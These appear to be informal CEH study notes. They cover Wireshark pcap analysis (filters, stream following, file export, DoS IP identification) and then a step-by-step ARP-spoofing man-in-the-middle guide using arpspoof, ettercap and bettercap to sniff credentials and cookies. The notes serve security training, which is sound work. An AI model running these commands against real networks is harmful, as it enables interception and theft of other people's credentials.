 WIRESHARK > Pcap File Analysis

 *Pcap (Packet Capture) Fole structure 
>Filtering packets 
>Follo up Streams
>Finding Files
>Finding Comments
>Search Strings
 
 *Dos Attack
 *DDos Attack
 
....Denial of service........

 1com to 1 server ---dos attack
 many comp to 1 server ---ddos attack
 
 1. how filtering Packets can be done?.............
ans.
    >click on apply on display filter
write>tcp.flags.syn==1 (if the code is right then it will show green light)
 >then it willl show the syn>ack pakets,this is what will do to get a dos attack. 	
 >also can put http or others,
 
 2.Follow streams...........
 
 >select a packet >right click ,select follow > select streams(or/cntrl+alt+shift+t/u/e/s/h)
 >so, we get to know what exact conversession is happening, 
  *red part= it's we,sender,about what we r sending,,, *blue part= response from the server or our target.
 > to swicth the filter select the <stream button> in bottom right corner.
 
 3.Extracting Files (are we able to se any txt file)
  >fle >export object > select any(ex:htp) > to get text file (click on content type) >we will get in top> i can save it also using the save buton
 
 4.Finding comments
 
 >select a file >go to bottom left corner option <with a pen> >click >there will be comments if they have >also can check for other properties
 
 5. search/finding for specific strings from the capture pckt 
 
 >by hot keys (cntrl+F) >then will get an otion >then search for according to the scenerio.
 
 *Dos/DDos = *few things to do after instant open a file
   qs.  i> what r the ips that r associated with dos or ddos attack?
		so how we can nevigate it?...
   ans. >statistics section >conversation >ipv4 > will c source & dest ip> we can filter it by byte section >then assume which r supposed to  
   
   
   ================================================================================================================================================
   
   How to use wireshark, how to capture packets.
   
   METHOD 1: MITM USING ARPSPOOF + WIRESHARK (MOST IMPORTANT)
✅ Step 1: Enable IP Forwarding (MANDATORY)
sudo echo 1 > /proc/sys/net/ipv4/ip_forward


Verify:

cat /proc/sys/net/ipv4/ip_forward


Output should be 1.

✅ Step 2: Identify Target & Gateway
ip a
ip route


Example:

Victim: 192.168.1.10

Gateway: 192.168.1.1

Interface: eth0

✅ Step 3: Start ARP Poisoning

Open 2 terminals.

Terminal 1 (Victim spoofing)
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1

Terminal 2 (Gateway spoofing)
sudo arpspoof -i eth0 -t 192.168.1.1 192.168.1.10


✔ Now attacker is in the middle.

✅ Step 4: Capture Traffic (Wireshark)
sudo wireshark


Filter:

http


Look for:

usernames

passwords

cookies

URLs

📌 CEH exam loves HTTP credential sniffing

🔴 METHOD 2: MITM USING ETTERCAP (CEH FAVORITE TOOL)
✅ Step 1: Start Ettercap GUI
sudo ettercap -G

✅ Step 2: Configure

Sniff → Unified sniffing

Select interface

Hosts → Scan for hosts

Add:

Victim → Target 1

Gateway → Target 2

✅ Step 3: Launch Attack
Mitm → ARP poisoning → Sniff remote connections


✔ Credentials will appear in Ettercap logs.

🔴 METHOD 3: MITM USING BETTERCAP (MODERN TOOL)
sudo bettercap -iface eth0


Inside bettercap:

net.probe on
set arp.spoof.targets 192.168.1.10
arp.spoof on
net.sniff on


✔ Used in CEH v12 content.